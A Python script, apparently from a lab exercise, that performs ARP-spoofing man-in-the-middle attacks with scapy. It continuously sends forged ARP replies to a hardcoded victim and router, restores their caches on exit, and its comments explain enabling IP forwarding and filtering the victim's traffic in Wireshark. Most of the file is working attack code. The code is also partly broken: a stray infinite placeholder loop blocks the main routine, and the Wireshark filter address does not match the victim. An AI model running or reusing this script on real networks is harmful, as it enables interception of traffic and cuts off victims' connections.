# arp_spoofing.py
# N.B. Once this Python script is launched, the victim's internet connection will no longer work.
# To restore the victim's internet connection, the attacker must run the following commands on their own terminal:
#
#   sudo iptables -P FORWARD ACCEPT
#   sudo sysctl -w net.ipv4.ip_forward=1
#
# After that, the internet connection for the victim will be restored.
# In Wireshark, to monitor traffic from the victim: ip.src == 192.168.58.129
#
# Clears all entries from the system’s ARP/neighbor cache and shows detailed statistics before and after the flush.
# sudo ip -s -s neigh flush all



from scapy.all import ARP, send
import time

# Function to send ARP spoofing packets to the victim
def vittima_spoof(victim_ip, victim_mac, fake_mac, fake_ip):
    # Create a forged ARP reply packet
    arp_reply = ARP()
    arp_reply.op = 2  # Operation type 2 means 'ARP reply' (is-at)
    arp_reply.pdst = victim_ip       # Target IP (the victim's IP address)
    arp_reply.hwdst = victim_mac     # Target MAC (the victim's MAC address)
    arp_reply.hwsrc = fake_mac       # Source MAC (attacker's MAC, pretending to be the router)
    arp_reply.psrc = fake_ip         # Source IP (spoofed IP, the router's IP)
    # Send the packet to the victim (silent mode)
    send(arp_reply, verbose=False)

# Function to send ARP spoofing packets to the router
def router_spoof(router_ip, router_mac, fake_mac, fake_ip):
    # Create a forged ARP reply packet
    arp_reply = ARP()
    arp_reply.op = 2  # Operation type 2 means 'ARP reply'
    arp_reply.pdst = router_ip       # Target IP (the router's IP address)
    arp_reply.hwdst = router_mac     # Target MAC (the router's MAC address)
    arp_reply.hwsrc = fake_mac       # Source MAC (attacker's MAC, pretending to be the victim)
    arp_reply.psrc = fake_ip         # Source IP (spoofed IP, the victim's IP)
    # Send the packet to the router (silent mode)
    send(arp_reply, verbose=False)



def leaving_quietly(victim_ip, victim_mac, router_ip, router_mac):
    # --- Restore the router's ARP table ---
    # We create an ARP packet to send the correct mapping to the router's ARP cache
    arp_response = ARP()

    # Set ARP operation type: 2 means 'ARP reply'
    arp_response.op = 2

    # Set the IP address of the router as the target
    arp_response.pdst = router_ip  # Router's IP address

    # Set the MAC address of the router as the target hardware address
    arp_response.hwdst = router_mac # Router's MAC address

    # Set the real MAC address of the victim (so the router learns the correct binding)
    arp_response.hwsrc = victim_mac # Victim's MAC address

    # Set the victim's IP address as the source IP
    arp_response.psrc = victim_ip  # Victim's IP address

    # Send the ARP packet to the router to fix its ARP table
    send(arp_response)

    # --- Restore the victim's ARP table (typically Windows) ---
    # Create another ARP reply to inform the victim of the correct router MAC
    arp_response = ARP()

    # Again, set operation type to ARP reply
    arp_response.op = 2

    # Set the victim's IP address as the destination
    arp_response.pdst = victim_ip # Victim's IP address

    # Set the victim's MAC address as the destination hardware
    arp_response.hwdst = victim_mac # Victim's MAC address

    # Set the real MAC address of the router (to reestablish trust)
    arp_response.hwsrc = router_mac # Router's MAC address

    # Set the router's IP address as the source IP
    arp_response.psrc = router_ip # Router's IP address

    # Send the ARP packet to the victim to fix its ARP table
    send(arp_response)

# If the script is interrupted manually (e.g., with Ctrl+C), handle it gracefully
try:
    # Simulate the main program execution (e.g., ARP spoofing or MITM logic)
    while True:
        # This is where the attack logic would go (e.g., sending spoof packets)
        pass  # Placeholder for the active attack code
except KeyboardInterrupt as err:
    # When a keyboard interrupt occurs, restore the ARP tables
    print("Exiting... ARP tables have been restored.")





# Check if the script is being executed directly (not imported as a module)
if __name__ == "__main__":
    # Define IP and MAC addresses (can be parameterized for flexibility)
    victim_ip = "192.168.25.128"          # Victim's IP address
    victim_mac = "00:0c:29:f7:58:9e"      # Victim's MAC address
    router_ip = "192.168.25.2"            # Router's IP address
    router_mac = "00:50:56:ee:55:0c"      # Router's MAC address
    attacker_mac = "00:0c:29:39:32:79"    # Attacker's MAC address

    try:
        # Infinite loop to continuously send ARP spoof packets
        while True:
            # Spoof the victim to believe the attacker is the router
            vittima_spoof(victim_ip, victim_mac, attacker_mac, router_ip)
            # Spoof the router to believe the attacker is the victim
            router_spoof(router_ip, router_mac, attacker_mac, victim_ip)
            # Wait for 2 seconds before sending the next set of spoofed packetsrep
            time.sleep(2)
    except KeyboardInterrupt:
        # Graceful exit when the user presses Ctrl+C
        leaving_quietly(victim_ip, victim_mac, router_ip, router_mac)
        print("Exiting the script")



# lato vittima
# arp -a (router e attaccante dovrebbero avere stesso mac)


# per ripristinare: lato attaccante
# sudo iptables -P FORWARD ACCEPT
# sudo sysctl -w net.ipv4.ip_forward=1